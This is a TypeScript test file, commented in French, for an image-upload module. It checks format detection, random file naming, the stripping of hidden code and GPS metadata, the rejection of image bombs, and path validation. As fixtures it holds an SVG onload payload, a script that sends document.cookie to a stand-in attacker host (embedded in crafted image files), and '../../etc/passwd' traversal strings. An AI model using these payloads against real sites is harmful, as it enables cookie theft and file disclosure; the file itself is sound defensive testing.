import sharp from "sharp";
import { describe, expect, it } from "vitest";
import { formatReel, idFichier, nomFichier, photoAcceptee, reconstruireImage } from "@/lib/serveur/fichiers";

// Petites images réelles de 4 × 4 pixels.
const JPG = Buffer.from(
  "/9j/4AAQSkZJRgABAQAAAQABAAD/2wBDAAgGBgcGBQgHBwcJCQgKDBQNDAsLDBkSEw8UHRofHh0aHBwgJC4nICIsIxwcKDcpLDAxNDQ0Hyc5PTgyPC4zNDL/2wBDAQkJCQwLDBgNDRgyIRwhMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjL/wAARCAAEAAQDASIAAhEBAxEB/8QAHwAAAQUBAQEBAQEAAAAAAAAAAAECAwQFBgcICQoL/8QAtRAAAgEDAwIEAwUFBAQAAAF9AQIDAAQRBRIhMUEGE1FhByJxFDKBkaEII0KxwRVS0fAkM2JyggkKFhcYGRolJicoKSo0NTY3ODk6Q0RFRkdISUpTVFVWV1hZWmNkZWZnaGlqc3R1dnd4eXqDhIWGh4iJipKTlJWWl5iZmqKjpKWmp6ipqrKztLW2t7i5usLDxMXGx8jJytLT1NXW19jZ2uHi4+Tl5ufo6erx8vP09fb3+Pn6/8QAHwEAAwEBAQEBAQEBAQAAAAAAAAECAwQFBgcICQoL/8QAtREAAgECBAQDBAcFBAQAAQJ3AAECAxEEBSExBhJBUQdhcRMiMoEIFEKRobHBCSMzUvAVYnLRChYkNOEl8RcYGRomJygpKjU2Nzg5OkNERUZHSElKU1RVVldYWVpjZGVmZ2hpanN0dXZ3eHl6goOEhYaHiImKkpOUlZaXmJmaoqOkpaanqKmqsrO0tba3uLm6wsPExcbHyMnK0tPU1dbX2Nna4uPk5ebn6Onq8vP09fb3+Pn6/9oADAMBAAIRAxEAPwCOiiivmj7A/9k=",
  "base64",
);
const PNG = Buffer.from("iVBORw0KGgoAAAANSUhEUgAAAAQAAAAECAIAAAAmkwkpAAAAFElEQVR4nGM8kWLEAANMDEgANwcARfYBZhhDpbAAAAAASUVORK5CYII=", "base64");
const WEBP = Buffer.from("UklGRjoAAABXRUJQVlA4IC4AAADwAQCdASoEAAQAAUAmJaACdLoB+AAEyAAA/q4X/zYEDND6YP/SbPE2eJs+OYAA", "base64");

describe("format réel des images envoyées", () => {
  it("reconnaît JPG, PNG et WebP d'après leur contenu", () => {
    expect(formatReel(JPG)?.type).toBe("image/jpeg");
    expect(formatReel(PNG)?.type).toBe("image/png");
    expect(formatReel(WEBP)?.type).toBe("image/webp");
  });

  it("refuse un fichier déguisé ou tronqué", () => {
    expect(formatReel(Buffer.from("<svg onload=alert(1)>…</svg>"))).toBeUndefined();
    expect(formatReel(Buffer.from("%PDF-1.7 faux document renommé en photo.jpg"))).toBeUndefined();
    expect(formatReel(Buffer.from("GIF89a" + "x".repeat(40)))).toBeUndefined();
    expect(formatReel(JPG.subarray(0, JPG.length - 10))).toBeUndefined(); // JPEG sans sa fin
    expect(formatReel(PNG.subarray(0, PNG.length - 12))).toBeUndefined(); // PNG sans bloc IEND
    expect(formatReel(WEBP.subarray(0, WEBP.length - 8))).toBeUndefined(); // WebP dont la taille ne correspond pas
  });
});

describe("nom donné au fichier enregistré", () => {
  it("est aléatoire, avec l'extension du format réel, et accepté comme adresse de photo", () => {
    const a = nomFichier("jpg");
    expect(a).toMatch(/^[0-9a-f]{32}\.jpg$/);
    expect(nomFichier("jpg")).not.toBe(a);
    expect(photoAcceptee(`/api/fichiers/${a}`)).toBe(true);
    expect(photoAcceptee("/api/fichiers/../../etc/passwd")).toBe(false);
    expect(photoAcceptee("https://exemple.com/photo.jpg")).toBe(false);
  });
});

// Image piégée : une vraie photo (avec position GPS et téléphone), plus du code caché dans un bloc « commentaire ».
const CODE = "<script>fetch('https://pirate.example/?c='+document.cookie)</script>";
async function photoPiegee(format: "jpeg" | "png" | "webp") {
  const base = sharp({ create: { width: 64, height: 48, channels: 3, background: "#2a7" } }).withExif({
    IFD0: { Make: "TelephonePirate", Model: "X1" },
    IFD3: { GPSLatitudeRef: "N", GPSLatitude: "14/1 41/1 0/1", GPSLongitudeRef: "W", GPSLongitude: "17/1 26/1 0/1" },
  });
  const photo = await base[format]().toBuffer();
  if (format !== "jpeg") return Buffer.concat([photo, Buffer.from(CODE)]);
  const code = Buffer.from(CODE);
  const bloc = Buffer.concat([Buffer.from([0xff, 0xfe, 0, code.length + 2]), code]);
  return Buffer.concat([photo.subarray(0, 2), bloc, photo.subarray(2)]);
}

describe("reconstruction des images envoyées", () => {
  it("une image piégée passe le contrôle du format : c'est pour cela qu'on la reconstruit", async () => {
    const piege = await photoPiegee("jpeg");
    expect(formatReel(piege)?.type).toBe("image/jpeg");
    expect(piege.includes(CODE)).toBe(true);
  });

  for (const [format, type] of [
    ["jpeg", "image/jpeg"],
    ["png", "image/png"],
    ["webp", "image/webp"],
  ] as const) {
    it(`${format} : le code caché, la position GPS et le téléphone disparaissent, l'image reste`, async () => {
      const propre = await reconstruireImage(await photoPiegee(format), type);
      expect(propre).not.toBeNull();
      expect(formatReel(propre!)?.type).toBe(type);
      expect(propre!.includes("<script")).toBe(false);
      expect(propre!.includes("pirate.example")).toBe(false);
      expect(propre!.includes("TelephonePirate")).toBe(false);
      const meta = await sharp(propre!).metadata();
      expect(meta.exif).toBeUndefined();
      expect([meta.width, meta.height]).toEqual([64, 48]);
    });
  }

  it("refuse un fichier qui n'est pas une vraie image, même avec un début d'image", async () => {
    const faux = Buffer.concat([Buffer.from([0xff, 0xd8, 0xff, 0xe0]), Buffer.from(CODE), Buffer.from([0xff, 0xd9])]);
    expect(await reconstruireImage(faux, "image/jpeg")).toBeNull();
  });

  it("refuse une « bombe » d'image (dimensions gigantesques)", async () => {
    const bombe = await sharp({ create: { width: 10_000, height: 5_000, channels: 3, background: "#000" } })
      .png({ compressionLevel: 9 })
      .toBuffer();
    expect(await reconstruireImage(bombe, "image/png")).toBeNull();
  });

  it("réduit une très grande photo à 4000 pixels de côté", async () => {
    const grande = await sharp({ create: { width: 6000, height: 3000, channels: 3, background: "#888" } })
      .jpeg()
      .toBuffer();
    const meta = await sharp((await reconstruireImage(grande, "image/jpeg"))!).metadata();
    expect([meta.width, meta.height]).toEqual([4000, 2000]);
  });
});

describe("adresse d'une pièce d'identité", () => {
  it("n'accepte que les fichiers de notre stockage, nommés par le serveur", () => {
    const nom = nomFichier("jpg");
    expect(idFichier(`/api/fichiers/${nom}`)).toBe(nom);
    expect(idFichier("https://pirate.example/api/fichiers/" + nom)).toBeUndefined();
    expect(idFichier("/api/fichiers/../../etc/passwd")).toBeUndefined();
    expect(idFichier("cni_recto.jpg")).toBeUndefined();
    expect(idFichier(undefined)).toBeUndefined();
  });
});
